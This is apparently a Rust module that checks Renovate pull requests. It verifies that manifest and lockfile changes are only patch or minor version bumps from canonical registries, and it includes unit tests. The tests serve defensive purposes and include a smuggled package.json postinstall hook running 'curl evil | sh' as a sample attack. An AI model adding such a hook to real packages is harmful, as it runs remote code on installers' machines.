//! Version-bump classifier for the Category C Renovate exception.
//!
//! Fails closed:
//! - In manifest files (`package.json`, `pyproject.toml`, `Cargo.toml`, `go.mod`), every added or
//!   removed line must carry a recognisable dependency `(identity, semver)` entry, removed and
//!   added sets must match 1-to-1 by dependency identity (no swaps, metadata edits, or smuggled
//!   fields), and every transition must be a non-breaking patch or minor bump (`0.x` allows patch
//!   bumps only).
//! - In paired modified lockfiles (`Cargo.lock`, `package-lock.json`, `pnpm-lock.yaml`, `uv.lock`,
//!   `go.sum`), every added URL/source must stay on that ecosystem's canonical HTTPS registry host
//!   (rejecting `git+`, `http://`, `file://`, `ssh://`, `path`, and foreign hosts), and any bumped
//!   lockfile package version must also be patch or minor.

use std::collections::{BTreeMap, BTreeSet};

use github_gateway_protocol::{FileStatus, PrFile};

use super::floors::{RenovateEcosystem, renovate_lockfile_ecosystem, renovate_manifest_ecosystem};
use super::lockfile::{self, LockfileRef, LockfileValidator, lockfile_format};
use super::manifest_parser::{
    TomlManifestPair, extract_named_version, parse_hunk_starts, toml_line_in_allowed_table,
    update_toml_section,
};

/// Simple `major.minor.patch` triple.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) struct Semver {
    /// Major version.
    pub(crate) major: u64,
    /// Minor version.
    pub(crate) minor: u64,
    /// Patch version.
    pub(crate) patch: u64,
}

impl Semver {
    /// Parses `X.Y.Z` with optional `v`, `^`, `~`, or `=` prefixes and rejects version suffixes.
    pub(crate) fn parse(raw: &str) -> Option<Self> {
        parse_semver(raw)
    }

    /// Whether moving from `self` to `next` is a non-breaking patch or minor bump.
    /// For `0.x` versions, only patch bumps are treated as non-breaking.
    pub(crate) fn is_patch_or_minor_to(self, next: Self) -> bool {
        self.major == next.major
            && ((self.major == 0 && self.minor == next.minor && next.patch > self.patch)
                || (self.major > 0 && (next.minor, next.patch) > (self.minor, self.patch)))
    }
}

fn parse_semver(raw: &str) -> Option<Semver> {
    let trimmed = raw.trim().trim_start_matches(['v', '^', '~', '=']);
    if trimmed.contains(['-', '+']) {
        return None;
    }
    let mut parts = trimmed.split('.');
    let major = parts.next()?.parse::<u64>().ok()?;
    let minor = parts.next()?.parse::<u64>().ok()?;
    let patch = parts.next()?.parse::<u64>().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some(Semver {
        major,
        minor,
        patch,
    })
}

struct BumpCollector<'a> {
    in_hunk: bool,
    current_manifest: Option<String>,
    toml_section_allowed: Option<bool>,
    old_line: usize,
    new_line: usize,
    paired_lockfiles: &'a BTreeSet<String>,
    toml_manifests: &'a BTreeMap<String, TomlManifestPair>,
    lockfile_validator: LockfileValidator,
    removed: BTreeMap<(String, String), Semver>,
    added: BTreeMap<(String, String), Semver>,
}

/// The removed and added dependency versions collected from a diff.
struct CollectedBumps {
    removed: BTreeMap<(String, String), Semver>,
    added: BTreeMap<(String, String), Semver>,
}

impl CollectedBumps {
    /// Whether both sides name the same dependency identities without duplicates.
    fn same_dependency_set(&self) -> bool {
        !self.removed.is_empty()
            && self.removed.len() == self.added.len()
            && self.removed.keys().all(|key| self.added.contains_key(key))
    }

    fn has_manifest(&self, manifest: &str) -> bool {
        self.removed.keys().any(|(path, _)| path == manifest)
    }
}

/// Checks that every added/removed line in `diff` is a parseable `(dependency, version)` line,
/// that the removed and added dependency sets are identical per manifest (no swaps or duplicate
/// keys), and that every dependency's transition is a non-breaking patch or minor bump.
#[cfg(test)]
pub(crate) fn all_bumps_are_patch_or_minor(diff: &str) -> bool {
    let empty_locks = BTreeSet::new();
    let empty_cargo = BTreeMap::new();
    check_bumps(diff, &empty_locks, &empty_cargo).is_some()
}

/// Like [`all_bumps_are_patch_or_minor`], while permitting modified lockfiles whose companion
/// manifest in the same or child directory has verified patch/minor bumps in `diff`, and
/// resolving exact enclosing TOML dependency tables from `toml_manifests` (failing closed when a
/// table cannot be verified).
pub(crate) fn all_bumps_are_patch_or_minor_for_files(
    diff: &str,
    files: &[PrFile],
    toml_manifests: &BTreeMap<String, TomlManifestPair>,
) -> bool {
    let pairs = paired_lockfile_manifests(files);
    let lockfiles: BTreeSet<String> = pairs.keys().cloned().collect();
    let Some(bumps) = check_bumps(diff, &lockfiles, toml_manifests) else {
        return false;
    };
    pairs
        .values()
        .all(|manifests| manifests.iter().any(|path| bumps.has_manifest(path)))
}

fn check_bumps(
    diff: &str,
    paired_lockfiles: &BTreeSet<String>,
    toml_manifests: &BTreeMap<String, TomlManifestPair>,
) -> Option<CollectedBumps> {
    let bumps = collect_bumps(diff, paired_lockfiles, toml_manifests)?;
    let valid = bumps.same_dependency_set()
        && bumps.removed.iter().all(|(key, old)| {
            bumps
                .added
                .get(key)
                .is_some_and(|new| old.is_patch_or_minor_to(*new))
        });
    valid.then_some(bumps)
}

fn paired_lockfile_manifests(files: &[PrFile]) -> BTreeMap<String, Vec<String>> {
    files
        .iter()
        .filter_map(|file| {
            matching_manifests(file, files)
                .map(|manifests| (file.path.as_str().to_owned(), manifests))
        })
        .collect()
}

fn matching_manifests(lockfile: &PrFile, files: &[PrFile]) -> Option<Vec<String>> {
    if lockfile.status != FileStatus::Modified {
        return None;
    }
    let eco = renovate_lockfile_ecosystem(lockfile.path.as_str())?;
    let manifests: Vec<String> = files
        .iter()
        .filter(|candidate| is_matching_manifest(lockfile.path.as_str(), eco, candidate))
        .map(|candidate| candidate.path.as_str().to_owned())
        .collect();
    (!manifests.is_empty()).then_some(manifests)
}

fn is_matching_manifest(lock_path: &str, eco: RenovateEcosystem, candidate: &PrFile) -> bool {
    candidate.status == FileStatus::Modified
        && renovate_manifest_ecosystem(candidate.path.as_str()) == Some(eco)
        && manifest_in_lockfile_scope(lock_path, candidate.path.as_str())
}

fn manifest_in_lockfile_scope(lock_path: &str, manifest_path: &str) -> bool {
    let Some((lock_dir, _)) = lock_path.rsplit_once('/') else {
        return true;
    };
    let Some(rest) = manifest_path.strip_prefix(lock_dir) else {
        return false;
    };
    rest.starts_with('/')
}

fn collect_bumps(
    diff: &str,
    paired_lockfiles: &BTreeSet<String>,
    toml_manifests: &BTreeMap<String, TomlManifestPair>,
) -> Option<CollectedBumps> {
    let mut state = BumpCollector {
        in_hunk: false,
        current_manifest: None,
        toml_section_allowed: None,
        old_line: 0,
        new_line: 0,
        paired_lockfiles,
        toml_manifests,
        lockfile_validator: lockfile::new_validator(),
        removed: BTreeMap::new(),
        added: BTreeMap::new(),
    };

    if !diff.lines().all(|line| collect_bump_line(line, &mut state)) {
        return None;
    }
    if !lockfile::finish(&state.lockfile_validator) {
        return None;
    }
    Some(CollectedBumps {
        removed: state.removed,
        added: state.added,
    })
}

fn collect_bump_line(line: &str, state: &mut BumpCollector<'_>) -> bool {
    if line.starts_with("diff --git ") {
        state.in_hunk = false;
        state.toml_section_allowed = None;
        state.old_line = 0;
        state.new_line = 0;
        lockfile::reset_file(&mut state.lockfile_validator);
        state.current_manifest = manifest_from_git_header(line);
        return true;
    }
    if line.starts_with("@@ ") {
        return enter_hunk(line, state);
    }
    if !state.in_hunk {
        update_manifest(line, state);
        return true;
    }
    let Some(manifest) = state.current_manifest.clone() else {
        return false;
    };
    if state.paired_lockfiles.contains(&manifest) {
        return inspect_paired_lockfile(&manifest, line, &mut state.lockfile_validator);
    }
    collect_manifest_hunk_line(&manifest, line, state)
}

fn enter_hunk(line: &str, state: &mut BumpCollector<'_>) -> bool {
    let Some((old_start, new_start)) = parse_hunk_starts(line) else {
        return false;
    };
    state.in_hunk = true;
    state.toml_section_allowed = None;
    state.old_line = old_start;
    state.new_line = new_start;
    lockfile::start_hunk(&mut state.lockfile_validator);
    true
}

fn inspect_paired_lockfile(manifest: &str, line: &str, validator: &mut LockfileValidator) -> bool {
    let (Some(eco), Some(format)) = (
        renovate_lockfile_ecosystem(manifest),
        lockfile_format(manifest),
    ) else {
        return false;
    };
    lockfile::inspect_line(
        validator,
        LockfileRef {
            path: manifest,
            eco,
            format,
        },
        line,
    )
}

fn toml_manifest_eco(manifest: &str) -> Option<RenovateEcosystem> {
    renovate_manifest_ecosystem(manifest)
        .filter(|eco| matches!(eco, RenovateEcosystem::Cargo | RenovateEcosystem::Python))
}

fn collect_manifest_hunk_line(manifest: &str, line: &str, state: &mut BumpCollector<'_>) -> bool {
    let toml_eco = toml_manifest_eco(manifest);
    if let Some(rest) = line.strip_prefix(' ') {
        maybe_update_toml_section(toml_eco, rest, &mut state.toml_section_allowed);
        state.old_line += 1;
        state.new_line += 1;
        return true;
    }
    if let Some(rest) = line.strip_prefix('-') {
        let ok = toml_change_allowed(manifest, toml_eco, false, rest, state)
            && insert_named_version(manifest, rest, &mut state.removed);
        state.old_line += 1;
        return ok;
    }
    if let Some(rest) = line.strip_prefix('+') {
        let ok = toml_change_allowed(manifest, toml_eco, true, rest, state)
            && insert_named_version(manifest, rest, &mut state.added);
        state.new_line += 1;
        return ok;
    }
    true
}

#[expect(
    clippy::too_many_arguments,
    reason = "checks manifest path, TOML ecosystem, side, expected line text, and collector state"
)]
fn toml_change_allowed(
    manifest: &str,
    toml_eco: Option<RenovateEcosystem>,
    is_added: bool,
    expected_line: &str,
    state: &BumpCollector<'_>,
) -> bool {
    let Some(eco) = toml_eco else {
        return true;
    };
    let Some(pair) = state.toml_manifests.get(manifest) else {
        return state.toml_section_allowed == Some(true);
    };
    let (content, line_no) = if is_added {
        (&pair.head, state.new_line)
    } else {
        (&pair.base, state.old_line)
    };
    toml_line_in_allowed_table(eco, content, line_no, expected_line)
}

fn maybe_update_toml_section(
    toml_eco: Option<RenovateEcosystem>,
    context_line: &str,
    slot: &mut Option<bool>,
) {
    if let Some(eco) = toml_eco {
        update_toml_section(eco, context_line, slot);
    }
}

/// The destination path of a `diff --git a/<path> b/<path>` header, as a manifest fallback.
fn manifest_from_git_header(line: &str) -> Option<String> {
    let rest = line.strip_prefix("diff --git ")?;
    let (_, destination) = rest.rsplit_once(" b/")?;
    Some(destination.to_owned())
}

fn update_manifest(line: &str, state: &mut BumpCollector<'_>) {
    if let Some(rest) = line.strip_prefix("+++ b/") {
        state.current_manifest = Some(rest.to_owned());
    } else if line == "+++ /dev/null" {
        state.current_manifest = None;
    }
}

fn insert_named_version(
    manifest: &str,
    line: &str,
    target: &mut BTreeMap<(String, String), Semver>,
) -> bool {
    let Some((name, ver)) = extract_named_version(manifest, line) else {
        return false;
    };
    target.insert((manifest.to_owned(), name), ver).is_none()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn bumps_must_strictly_increase_without_changing_major_or_zero_series_minor() {
        [
            ("1.2.3", "1.2.4", true),
            ("1.2.3", "1.3.0", true),
            ("1.2.3", "1.2.3", false),
            ("1.2.3", "1.1.9", false),
            ("1.2.3", "2.0.0", false),
            ("1.2.3", "2.3.4", false),
            ("0.1.0", "0.1.1", true),
            ("0.1.0", "0.1.0", false),
            ("0.1.2", "0.1.1", false),
            ("0.1.0", "0.2.0", false),
            ("0.1.0", "0.2.1", false),
        ]
        .into_iter()
        .for_each(assert_bump);
    }

    fn assert_bump((from, to, allowed): (&str, &str, bool)) {
        let old = Semver::parse(from).unwrap();
        let new = Semver::parse(to).unwrap();
        assert_eq!(old.is_patch_or_minor_to(new), allowed, "{from} -> {to}");
    }

    #[test]
    fn git_destination_selects_the_manifest_until_an_explicit_deletion() {
        let header = "diff --git a/Cargo.toml b/Cargo.toml\nindex 1234567..abcdef0 100644\n";
        let hunk = "@@ -1,2 +1,2 @@\n [dependencies]\n-foo = \"1.2.3\"\n+foo = \"1.2.4\"\n";
        assert!(all_bumps_are_patch_or_minor(&format!("{header}{hunk}")));
        assert!(!all_bumps_are_patch_or_minor(&format!(
            "{header}+++ /dev/null\n{hunk}"
        )));
    }

    #[test]
    fn requires_at_least_one_bump_and_no_extra_dependencies() {
        assert!(!all_bumps_are_patch_or_minor(""));
        let extra = "+++ b/package.json\n@@ -1 +1,2 @@\n-\"foo\": \"1.0.0\"\n+\"foo\": \"1.0.1\",\n+\"bar\": \"2.0.0\"\n";
        assert!(!all_bumps_are_patch_or_minor(extra));
    }

    #[test]
    fn matches_by_dependency_identity_and_rejects_swaps_or_reordered_majors() {
        let reordered_patches = "\
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"alpha\": \"^1.2.3\",
-\"beta\": \"^2.0.0\"
+\"beta\": \"^2.0.1\",
+\"alpha\": \"^1.3.0\"
";
        assert!(all_bumps_are_patch_or_minor(reordered_patches));

        let swapped_name = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"good-pkg\": \"^1.2.3\"
+\"evil-pkg\": \"^1.2.4\"
";
        assert!(!all_bumps_are_patch_or_minor(swapped_name));

        let smuggled_same_line = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\", \"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_same_line));

        let smuggled_script = "\
--- a/package.json
+++ b/package.json
@@ -1 +1,2 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\",
+\"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_script));
    }

    #[test]
    fn accepts_the_same_dependency_bumped_in_separate_manifests() {
        let diff = "\
diff --git a/a/package.json b/a/package.json
--- a/a/package.json
+++ b/a/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
diff --git a/b/package.json b/b/package.json
--- a/b/package.json
+++ b/b/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
";
        assert!(all_bumps_are_patch_or_minor(diff));
    }

    #[test]
    fn rejects_major_bump_or_duplicate_within_one_manifest() {
        let major_in_one = "\
diff --git a/a/package.json b/a/package.json
--- a/a/package.json
+++ b/a/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
diff --git a/b/package.json b/b/package.json
--- a/b/package.json
+++ b/b/package.json
@@ -1 +1 @@
-\"foo\": \"2.0.0\"
+\"foo\": \"3.0.0\"
";
        assert!(!all_bumps_are_patch_or_minor(major_in_one));

        let duplicate_in_one = "\
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"foo\": \"1.2.3\"
-\"foo\": \"1.2.4\"
+\"foo\": \"1.2.5\"
+\"foo\": \"1.2.6\"
";
        assert!(!all_bumps_are_patch_or_minor(duplicate_in_one));
    }
}
